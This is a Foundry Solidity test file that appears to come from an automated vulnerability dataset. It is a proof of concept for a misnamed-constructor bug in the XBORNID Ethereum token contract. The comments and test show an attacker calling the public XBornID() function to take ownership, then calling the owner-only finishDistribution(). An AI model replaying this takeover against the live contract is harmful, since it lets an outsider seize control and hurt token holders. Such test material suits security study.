// SPDX-License-Identifier: MIT
// sample_id: ac_cve_extra/ethereum@0xd58132f2fbd65f02beee0626542e6ee059009ab4
// Bug: Misnamed constructor: XBornID() is a plain public function, so anyone can call it and set the owner to msg.sender.
// Test: attacker calls XBornID(); afterwards onlyOwner finishDistribution() succeeds for the attacker (owner is not public, so impact is shown through the modifier).
// Written by researchx-executor (no external LLM worker).
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

contract XBORNID_poc is Test {
    address deployer = address(0xD0D0);
    address attacker = address(0xBAD);
    address victim = address(0xBEEF);
    address t;

    function _call(address who, bytes memory data) internal returns (bool ok, bytes memory ret) {
        vm.prank(who);
        (ok, ret) = t.call(data);
    }
    function _u(bytes memory data) internal view returns (uint256) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (uint256));
    }
    function _a(bytes memory data) internal view returns (address) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (address));
    }

    function setUp() public {
        vm.deal(deployer, 100 ether); vm.deal(victim, 100 ether); vm.deal(attacker, 1 ether);
        vm.prank(deployer);
        t = deployCode("XBORNID.sol:XBORNID");

    }

    function test_XBornID_attackerTakesOwnership() public {

        (bool okBefore,) = _call(attacker, abi.encodeWithSignature("finishDistribution()"));
        assertFalse(okBefore, "privileged call blocked before");
        (bool ok,) = _call(attacker, abi.encodeWithSignature("XBornID()"));
        assertTrue(ok, "unprivileged call to XBornID succeeds");

        (bool okAfter,) = _call(attacker, abi.encodeWithSignature("finishDistribution()"));
        assertTrue(okAfter, "privileged call allowed after");
    }
}
